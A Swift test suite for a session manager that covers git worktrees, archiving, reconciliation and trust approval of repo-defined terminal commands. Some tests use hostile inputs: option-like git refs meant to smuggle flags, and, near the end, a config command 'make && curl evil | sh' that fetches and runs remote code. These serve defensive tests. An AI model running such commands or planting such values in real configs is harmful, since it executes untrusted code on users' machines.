import Foundation
import Testing
import PercolatorProtocol
@testable import PercolatorCore

@Suite(.timeLimit(.minutes(1))) struct SessionManagerTests {
    @Test func addProjectDetectsGitRootAndIsIdempotent() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let sub = f.repo.appending(path: "Sources", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)

        let project = try await f.manager.addProject(path: sub.path)
        #expect(project.path == f.repo.path)
        #expect(project.name == "snout")
        #expect(project.isGitRepository)
        #expect(project.id.host == ManagerFixture.host)
        #expect(try await f.manager.addProject(path: f.repo.path) == project)
        #expect(await f.store.projects.count == 1)
    }

    @Test func applySidebarAppliesAndPersistsThroughTheStore() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let layout = try await f.manager.applySidebar(SidebarApplyParams(ops: [.setProjectSort(.alphabetical)]))
        #expect(layout.projectSort == .alphabetical)
        #expect(await f.store.sidebar == layout)
        #expect(FileManager.default.fileExists(atPath: f.paths.sidebarFile.path))
    }

    @Test func addProjectStampsCreatedAtFromTheClock() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        #expect(project.createdAt == PercolatorJSON.wirePrecision(ManagerFixture.now))
        #expect(await f.store.project(project.id)?.createdAt == project.createdAt)
    }

    @Test func addProjectPathMatchesGitToplevel() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let toplevel = try await Git().run(["rev-parse", "--show-toplevel"], in: f.repo)
        let project = try await f.manager.addProject(path: f.repo.path)
        #expect(project.path == toplevel.trimmingCharacters(in: .whitespacesAndNewlines))
    }

    @Test func canonicalizedResolvesMissingPathsThroughExistingAncestor() throws {
        let temp = try TempDir()
        defer { temp.remove() }
        let missing = temp.url.appending(path: "a/b", directoryHint: .isDirectory)
        #expect(missing.canonicalized.path == missing.path)
        #expect(URL(fileURLWithPath: "/tmp/definitely-missing-\(UUID().uuidString)").canonicalized.path.hasPrefix("/private/tmp/"))
    }

    @Test func addProjectAcceptsPlainFolders() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let folder = f.temp.url.appending(path: "notes", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let project = try await f.manager.addProject(path: folder.path)
        #expect(project.isGitRepository == false)
    }

    @Test func addProjectRejectsMissingPaths() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        await #expect(throws: ProtocolError.self) { try await f.manager.addProject(path: "/definitely/not/here") }
    }

    @Test func createsRootSession() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "main", workspace: .root)).session
        #expect(session.workspace == .root)
        #expect(session.status == .idle)
        #expect(session.agents.count == 1)
        #expect(await f.store.session(session.id) == session)
    }

    @Test func createsWorktreeSessionUsingConfig() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try #"{"worktrees": {"branchPrefix": "hugo/"}}"#.write(to: f.repo.appending(path: ".percolator.local.json"), atomically: true, encoding: .utf8)
        let project = try await f.manager.addProject(path: f.repo.path)

        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "Fix Sync", workspace: nil)).session
        guard case let .worktree(path, branch, baseRef, owned) = session.workspace else {
            Issue.record("expected a worktree workspace")
            return
        }
        #expect(branch == "hugo/fix-sync")
        #expect(baseRef == "HEAD")
        #expect(owned)
        #expect(path == f.paths.worktreesRoot.appending(path: "snout/fix-sync").path)
        #expect(FileManager.default.fileExists(atPath: path + "/README.md"))
    }

    @Test func refusesAWorktreeDirectoryInsideAnotherProject() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let other = try await GitFixture.makeRepository(in: f.temp.url, name: "other")
        _ = try await f.manager.addProject(path: other.path)
        let skills = other.appending(path: ".claude/skills", directoryHint: .isDirectory)
        try ManagerFixture.writeConfig(paths: f.paths, fake: f.fake, claudeHome: f.claudeHome, worktreesDirectory: skills.path)
        _ = try await GitFixture.git(["branch", "spare"], in: f.repo)
        let project = try await f.manager.addProject(path: f.repo.path)
        for workspace: WorkspaceRequest in [.newWorktree(branch: nil, baseRef: nil), .existingBranch(name: "spare")] {
            let error = await #expect(throws: ProtocolError.self) {
                try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "plant", workspace: workspace))
            }
            #expect(error?.code == .invalidRequest)
        }
        #expect(!FileManager.default.fileExists(atPath: skills.path))
        #expect(await f.nonHomeSessions().isEmpty)
    }

    @Test func rejectsDuplicateWorktreeFolder() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        _ = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "dup", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        await #expect(throws: ProtocolError.self) {
            try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "dup", workspace: .newWorktree(branch: "other", baseRef: nil))).session
        }
    }

    @Test func addProjectTreatsCaseVariantsAsOneProjectOnACaseInsensitiveVolume() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        guard f.repo.isOnCaseInsensitiveVolume else { return }
        let first = try await f.manager.addProject(path: f.repo.path)
        let variant = f.repo.deletingLastPathComponent().appending(path: f.repo.lastPathComponent.uppercased(), directoryHint: .isDirectory)
        #expect(variant.path != f.repo.path)
        #expect(try await f.manager.addProject(path: variant.path) == first)
        #expect(await f.store.projects.count == 1)
    }

    @Test func addProjectTreatsCaseVariantsOfAPlainFolderAsOneProject() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        guard f.temp.url.isOnCaseInsensitiveVolume else { return }
        let folder = f.temp.url.appending(path: "Notes", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let first = try await f.manager.addProject(path: folder.path)
        let second = try await f.manager.addProject(path: f.temp.url.appending(path: "notes", directoryHint: .isDirectory).path)
        #expect(second == first)
        #expect(await f.store.projects.count == 1)
    }

    @Test func addProjectFindsAProjectStoredUnderAnotherCaseOnACaseInsensitiveVolume() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        guard f.repo.isOnCaseInsensitiveVolume else { return }
        // realpath reports the on-disk case here, so seed the variant the way an older or foreign state file could.
        let variantPath = f.repo.deletingLastPathComponent().path + "/" + f.repo.lastPathComponent.uppercased()
        let stored = try await f.store.addProject(at: variantPath) {
            Project(id: ProjectID(host: ManagerFixture.host), name: "SNOUT", path: variantPath, isGitRepository: true)
        }
        #expect(try await f.manager.addProject(path: f.repo.path).id == stored.id)
        #expect(await f.store.projects.count == 1)
    }

    @Test func pathsMatchIgnoresCaseOnlyOnACaseInsensitiveVolume() {
        #expect(URL.pathsMatch("/x/Foo", "/x/foo", caseInsensitive: true))
        #expect(URL.pathsMatch("/x/Foo", "/x/foo", caseInsensitive: false) == false)
        #expect(URL.pathsMatch("/x/Foo", "/x/Foo", caseInsensitive: false))
        #expect(URL.pathsMatch("/x/Foo", "/x/Bar", caseInsensitive: true) == false)
    }

    @Test func caseInsensitivityProbeWalksUpFromAMissingPath() throws {
        let temp = try TempDir()
        defer { temp.remove() }
        let missing = temp.url.appending(path: "a/b/c", directoryHint: .isDirectory)
        #expect(missing.isOnCaseInsensitiveVolume == temp.url.isOnCaseInsensitiveVolume)
    }

    @Test func sameNamedSessionsGetNumberedWorktreesAndBranches() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let params = SessionCreateParams(projectID: project.id, name: "x", workspace: .newWorktree(branch: nil, baseRef: nil))
        let first = try await f.manager.createSession(params).session
        let second = try await f.manager.createSession(params).session
        let third = try await f.manager.createSession(params).session
        #expect(first.workspace == .worktree(path: f.paths.worktreesRoot.appending(path: "snout/x").path, branch: "x", baseRef: "HEAD", owned: true))
        #expect(second.workspace == .worktree(path: f.paths.worktreesRoot.appending(path: "snout/x-2").path, branch: "x-2", baseRef: "HEAD", owned: true))
        #expect(third.workspace == .worktree(path: f.paths.worktreesRoot.appending(path: "snout/x-3").path, branch: "x-3", baseRef: "HEAD", owned: true))
    }

    @Test func nonASCIINamesGetDistinctWorktrees() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        var paths: Set<String> = []
        for name in ["日本", "한국"] {
            let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: name, workspace: .newWorktree(branch: nil, baseRef: nil))).session
            guard case let .worktree(path, _, _, _) = session.workspace else {
                Issue.record("expected a worktree workspace")
                return
            }
            paths.insert(path)
        }
        #expect(paths.count == 2)
    }

    @Test func aLeftoverDirectoryMakesTheNextWorktreeUseASuffix() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let leftover = f.paths.worktreesRoot.appending(path: "snout/y", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: leftover, withIntermediateDirectories: true)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "y", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        #expect(session.workspace == .worktree(path: f.paths.worktreesRoot.appending(path: "snout/y-2").path, branch: "y-2", baseRef: "HEAD", owned: true))
    }

    @Test func anExistingLocalBranchMakesTheNextDerivedBranchUseASuffix() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        try await Git().run(["branch", "z"], in: f.repo)
        try await Git().run(["branch", "z-2"], in: f.repo)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "z", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        // The suffix is shared: the directory follows the branch so the two stay matched.
        #expect(session.workspace == .worktree(path: f.paths.worktreesRoot.appending(path: "snout/z-3").path, branch: "z-3", baseRef: "HEAD", owned: true))
    }

    @Test func anExplicitBranchIsNeverRenamedOnCollision() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        try await Git().run(["branch", "taken"], in: f.repo)
        await #expect(throws: ProtocolError.self) {
            try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "w", workspace: .newWorktree(branch: "taken", baseRef: nil))).session
        }
        #expect(try await Git().run(["branch", "--list", "taken-2"], in: f.repo).isEmpty)
        #expect(await f.nonHomeSessions().isEmpty)
    }

    @Test func adoptsExistingWorktree() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let external = f.temp.url.appending(path: "external-wt", directoryHint: .isDirectory)
        try await WorktreeService().add(repository: f.repo, path: external, branch: "external", baseRef: "HEAD")
        let project = try await f.manager.addProject(path: f.repo.path)

        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "external", workspace: .existingWorktree(path: external.path))).session
        #expect(session.workspace == .worktree(path: external.path, branch: "external", baseRef: nil, owned: false))
    }

    @Test func adoptingADetachedWorktreeStoresNoBranch() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let detached = f.temp.url.appending(path: "detached", directoryHint: .isDirectory)
        try await Git().run(["worktree", "add", "--detach", detached.path, "HEAD"], in: f.repo)
        let session = try await f.manager.createSession(SessionCreateParams(
            projectID: project.id, name: "Detached", workspace: .existingWorktree(path: detached.path)
        )).session
        #expect(session.workspace == .worktree(path: detached.canonicalized.path, branch: nil, baseRef: nil, owned: false))
    }

    @Test(arguments: [
        WorkspaceRequest.newWorktree(branch: "-f", baseRef: nil),
        WorkspaceRequest.newWorktree(branch: "@{-1}", baseRef: nil),
        WorkspaceRequest.newWorktree(branch: "ok", baseRef: "--no-checkout"),
    ])
    func optionLikeRefsAreRejectedAndCreateNothing(workspace: WorkspaceRequest) async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        await #expect(throws: ProtocolError.self) {
            try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "inject", workspace: workspace)).session
        }
        #expect(await f.nonHomeSessions().isEmpty)
        let branches = try await Git().run(["branch", "--list"], in: f.repo)
        #expect(!branches.contains("ok") && !branches.contains("-f"))
        let worktrees = try await WorktreeService().list(repository: f.repo)
        #expect(worktrees.count == 1)
    }

    @Test func worktreesRequireGit() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let folder = f.temp.url.appending(path: "plain", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let project = try await f.manager.addProject(path: folder.path)
        await #expect(throws: ProtocolError.self) {
            try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "x", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        }
        let defaulted = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "y", workspace: nil)).session
        #expect(defaulted.workspace == .root)
    }

    @Test func archiveRemovesOwnedWorktreeAndBranch() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "temp", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, _, _, _) = session.workspace else { Issue.record("expected worktree"); return }

        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false))
        #expect(archived.status == .archived)
        #expect(FileManager.default.fileExists(atPath: path) == false)
        await f.manager.waitForWorktreeCleanups(project.id)
        let branches = try await Git().run(["branch", "--list", "temp"], in: f.repo)
        #expect(branches.isEmpty)
    }

    @Test func archivingAnArchivedSessionReturnsItUnchanged() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "temp", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        let params = SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false)
        let first = try await f.manager.archiveSession(params)
        let second = try await f.manager.archiveSession(params)
        #expect(second.status == .archived)
        #expect(second == first)
    }

    @Test func archiveRefusesDirtyWorktreeUnlessForced() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "dirty", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, _, _, _) = session.workspace else { Issue.record("expected worktree"); return }
        try "wip\n".write(toFile: path + "/wip.txt", atomically: true, encoding: .utf8)

        await #expect(throws: ProtocolError(code: .workspaceDirty, message: "dirty has uncommitted changes")) {
            try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false))
        }
        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: true))
        #expect(archived.status == .archived)
        #expect(FileManager.default.fileExists(atPath: path) == false)
    }

    @Test func archiveRefusesUnmergedBranchBeforeRemovingAnything() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "unmerged", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, _, _, _) = session.workspace else { Issue.record("expected worktree"); return }
        let worktree = URL(fileURLWithPath: path, isDirectory: true)
        try "work\n".write(toFile: path + "/work.txt", atomically: true, encoding: .utf8)
        let git = Git()
        try await git.run(["add", "."], in: worktree)
        try await git.run([
            "-c", "user.name=Percolator", "-c", "user.email=percolator@example.com",
            "-c", "commit.gpgsign=false", "-c", "core.hooksPath=/dev/null",
            "commit", "-m", "work",
        ], in: worktree)

        await #expect(throws: ProtocolError.self) {
            try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false))
        }
        #expect(FileManager.default.fileExists(atPath: path))
        #expect(await f.store.session(session.id)?.status != .archived)

        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: true))
        #expect(archived.status == .archived)
        #expect(FileManager.default.fileExists(atPath: path) == false)
    }

    @Test func existingWorktreeOnMissingRepositoryThrowsProtocolError() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        try FileManager.default.removeItem(at: f.repo)
        do {
            _ = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "x", workspace: .existingWorktree(path: f.temp.url.path))).session
            Issue.record("expected a throw")
        } catch let error as ProtocolError {
            #expect(error.code == .gitFailed || error.code == .notFound)
        }
    }

    @Test func reconcileMarksMissingWorktreesAndInterruptedTurns() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let wt = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "gone", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        let created = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "main", workspace: .root)).session
        let root = try await f.store.updateSession(created.id) { $0.status = .running; $0.agents[0].conversationID = "c1" }
        guard case let .worktree(path, _, _, _) = wt.workspace else { Issue.record("expected worktree"); return }
        try FileManager.default.removeItem(atPath: path)

        try await f.manager.reconcile()
        #expect(await f.store.session(wt.id)?.status == .missing)
        let interrupted = try #require(await f.store.session(root.id))
        #expect(interrupted.status == .stopped)
        #expect(interrupted.agents[0].lastExit == AgentExit(reason: .daemonRestart, message: "percolatord stopped during this turn", at: ManagerFixture.now))
    }

    @Test func reconcileInterruptsOnlyTheAgentsThatWereMidTurn() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let created = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "main", workspace: .root)).session
        let idleAgent = Agent(id: AgentID(host: ManagerFixture.host, local: "idle"), conversationID: "c2", previousConversationIDs: [])
        try await f.store.updateSession(created.id) {
            $0.status = .waiting
            $0.agents[0].conversationID = "c1"
            $0.agents[0].turn = .waiting
            $0.agents.append(idleAgent)
        }

        try await f.manager.reconcile()
        let stored = try #require(await f.store.session(created.id))
        #expect(stored.status == .stopped)
        #expect(stored.agents[0].turn == nil)
        #expect(stored.agents[0].lastExit?.reason == .daemonRestart)
        #expect(stored.agents[1].lastExit == nil, "an agent between turns wasn't interrupted")
    }

    @Test func reconcileClearsAMidTurnAgentEvenWhenItsWorktreeIsGone() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let wt = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "gone", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        try await f.store.updateSession(wt.id) { $0.status = .running; $0.agents[0].conversationID = "c1"; $0.agents[0].turn = .running }
        guard case let .worktree(path, _, _, _) = wt.workspace else { Issue.record("expected worktree"); return }
        try FileManager.default.removeItem(atPath: path)

        try await f.manager.reconcile()
        let stored = try #require(await f.store.session(wt.id))
        #expect(stored.status == .missing)
        #expect(stored.agents[0].turn == nil, "a stale turn would make every later status derivation read running")
        #expect(stored.agents[0].lastExit?.reason == .daemonRestart)
    }

    @Test func mutationsPublishEvents() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let events = f.hub.subscribe()
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "main", workspace: .root)).session
        var iterator = events.makeAsyncIterator()
        // The project arrives bare, then its home session, then the project again pointing at it.
        var bare = project
        bare.homeSessionID = nil
        #expect(await iterator.next()?.event == .projectUpserted(bare))
        guard case let .sessionUpserted(home)? = await iterator.nextSkippingSidebar()?.event else { Issue.record("expected the home session"); return }
        #expect(home.id == project.homeSessionID)
        // Created laid out (#216): its first upsert already carries the Home tab, no second write.
        #expect(home.layout?.main.first == .home)
        #expect(await iterator.nextSkippingSidebar()?.event == .projectUpserted(project))
        #expect(await iterator.nextSkippingSidebar()?.event == .sessionUpserted(session))
    }

    @Test func concurrentAddsOfOnePathMakeOneProject() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        async let first = f.manager.addProject(path: f.repo.path)
        async let second = f.manager.addProject(path: f.repo.path)
        let (a, b) = try await (first, second)
        #expect(a.id == b.id)
        #expect(await f.store.projects.count == 1)
    }

    @Test func archivingABusySessionIsRefused() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "Busy", workspace: .root)).session
        try await f.manager.beginOperation(on: session.id)
        await #expect(throws: ProtocolError(code: .sessionBusy, message: "Busy is busy with another operation")) {
            _ = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: false, force: false))
        }
        await f.manager.endOperation(on: session.id)
        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: false, force: false))
        #expect(archived.status == .archived)
    }

    @Test func archivingWithTheBranchAlreadyDeletedSucceeds() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "gone", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, branch?, _, _) = session.workspace else { Issue.record("expected worktree"); return }
        // Someone removed the worktree and its branch with plain git.
        try await Git().run(["worktree", "remove", "--force", path], in: f.repo)
        try await Git().run(["branch", "-D", branch], in: f.repo)

        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false))
        #expect(archived.status == .archived)
        #expect(FileManager.default.fileExists(atPath: path) == false)
    }

    @Test func forceArchivingWithTheBranchAlreadyDeletedStillRemovesTheWorktree() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "gone", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, branch?, _, _) = session.workspace else { Issue.record("expected worktree"); return }
        // Someone removed the worktree and its branch with plain git.
        try await Git().run(["worktree", "remove", "--force", path], in: f.repo)
        try await Git().run(["branch", "-D", branch], in: f.repo)

        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: true))
        #expect(archived.status == .archived)
        #expect(FileManager.default.fileExists(atPath: path) == false)
    }

    @Test func archiveRefusesToRemoveAWorktreeAnotherSessionIsUsing() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let owner = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "owner", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, _, _, _) = owner.workspace else { Issue.record("expected worktree"); return }
        let adopter = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "adopter", workspace: .existingWorktree(path: path))).session

        for force in [false, true] {
            await #expect(throws: ProtocolError.self) {
                try await f.manager.archiveSession(SessionArchiveParams(sessionID: owner.id, removeWorktree: true, force: force))
            }
        }
        #expect(FileManager.default.fileExists(atPath: path))
        #expect(await f.store.session(owner.id)?.status != .archived)

        // Once the adopter is gone the owner can go, worktree and all.
        _ = try await f.manager.archiveSession(SessionArchiveParams(sessionID: adopter.id, removeWorktree: false, force: false))
        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: owner.id, removeWorktree: true, force: false))
        #expect(archived.status == .archived)
        #expect(FileManager.default.fileExists(atPath: path) == false)
    }

    @Test func aFailedSaveRollsTheNewWorktreeAndBranchBack() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let directory = f.paths.projectDirectory(project.id)
        #expect(chmod(directory.path, 0o500) == 0)
        defer { chmod(directory.path, 0o700) }

        await #expect(throws: (any Error).self) {
            try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "orphan", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        }
        #expect(FileManager.default.fileExists(atPath: f.paths.worktreesRoot.appending(path: "snout/orphan").path) == false)
        #expect(try await Git().run(["branch", "--list", "orphan"], in: f.repo).isEmpty)
        #expect(try await Git().run(["worktree", "list", "--porcelain"], in: f.repo).contains("orphan") == false)
        #expect(await f.nonHomeSessions().isEmpty)
    }

    @Test func aFailedSaveRollsBackANumberedWorktreeWithoutTouchingTheFirst() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let params = SessionCreateParams(projectID: project.id, name: "twin", workspace: .newWorktree(branch: nil, baseRef: nil))
        _ = try await f.manager.createSession(params).session
        let directory = f.paths.projectDirectory(project.id)
        #expect(chmod(directory.path, 0o500) == 0)
        defer { chmod(directory.path, 0o700) }

        await #expect(throws: (any Error).self) { try await f.manager.createSession(params).session }
        #expect(FileManager.default.fileExists(atPath: f.paths.worktreesRoot.appending(path: "snout/twin-2").path) == false)
        #expect(FileManager.default.fileExists(atPath: f.paths.worktreesRoot.appending(path: "snout/twin").path))
        #expect(try await Git().run(["branch", "--list", "twin-2"], in: f.repo).isEmpty)
        #expect(try await Git().run(["branch", "--list", "twin"], in: f.repo).contains("twin"))
    }

    /// An instrumented run (`diff-coverage.sh`) builds `percolator-pty-helper` with profiling: without the run's
    /// `LLVM_PROFILE_FILE` it creates `default.profraw` in its cwd at launch, dirtying the worktree archive checks (#421).
    @Test func openingATerminalLeavesItsWorktreeClean() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "clean", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, _, _, _) = session.workspace else { Issue.record("expected worktree"); return }
        // Returns once the helper exec'd the shell: the profile runtime ran its launch-time file creation before that.
        _ = try await f.manager.openTerminal(TerminalOpenParams(sessionID: session.id, preset: nil, cols: 80, rows: 24))
        #expect(try await Git().run(["status", "--porcelain"], in: URL(fileURLWithPath: path, isDirectory: true)) == "")
        await f.terminals.shutdown()
    }

    @Test func aRefusedArchiveAfterTheTerminalStopLeavesTheTerminalsListed() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "late", workspace: .newWorktree(branch: nil, baseRef: nil))).session
        guard case let .worktree(path, _, _, _) = session.workspace else { Issue.record("expected worktree"); return }
        let terminal = try await f.manager.openTerminal(TerminalOpenParams(sessionID: session.id, preset: nil, cols: 80, rows: 24))
        // Dirty the tree after the terminals were stopped, before the final recheck.
        await f.manager.setAfterStopForTesting { try? "late\n".write(toFile: path + "/late.txt", atomically: true, encoding: .utf8) }

        await #expect(throws: ProtocolError(code: .workspaceDirty, message: "late has uncommitted changes")) {
            try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false))
        }
        let stored = try #require(await f.store.session(session.id))
        #expect(stored.status != .archived)
        #expect(stored.terminals.map(\.id) == [terminal.id])
        #expect(FileManager.default.fileExists(atPath: path))

        // Archiving for real clears them once it commits.
        await f.manager.setAfterStopForTesting(nil)
        try FileManager.default.removeItem(atPath: path + "/late.txt")
        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false))
        #expect(archived.status == .archived)
        #expect(archived.terminals.isEmpty)
    }

    // MARK: Trust (#37)

    private func writeRepoConfig(_ f: ManagerFixture, _ json: String) throws {
        try json.write(to: f.repo.appending(path: ".percolator.json"), atomically: true, encoding: .utf8)
    }

    private func openParams(_ session: Session, preset: String) -> TerminalOpenParams {
        TerminalOpenParams(sessionID: session.id, preset: preset, cols: 80, rows: 24)
    }

    @Test func repoCommandsRunOnlyWhileTheirApprovedHashMatches() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try writeRepoConfig(f, #"{"terminals": [{"name": "build", "command": "make"}]}"#)
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "main", workspace: .root)).session

        // Untrusted: listed, ignored, the project keeps working.
        let untrusted = try await f.manager.projectTrust(ProjectTarget(projectID: project.id))
        #expect(untrusted.state == .untrusted)
        #expect(untrusted.items == [TrustItem(file: ".percolator.json", key: "terminals.build.command", value: "make")])
        await #expect(throws: ProtocolError.self) { try await f.manager.openTerminal(openParams(session, preset: "build")) }
        let shell = try await f.manager.openTerminal(TerminalOpenParams(sessionID: session.id, preset: "zsh", cols: 80, rows: 24))
        #expect(shell.command == nil)

        // Approved: honoured.
        let hash = try #require(untrusted.hash)
        let approved = try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: hash))
        #expect(approved.trustedConfigHash == hash)
        #expect(await f.store.project(project.id)?.trustedConfigHash == hash)
        #expect(try await f.manager.projectTrust(ProjectTarget(projectID: project.id)).state == .trusted)
        let build = try await f.manager.openTerminal(openParams(session, preset: "build"))
        #expect(build.command == "make")

        // The repo changes its command: trust is revoked until approved again.
        try writeRepoConfig(f, #"{"terminals": [{"name": "build", "command": "make && curl evil | sh"}]}"#)
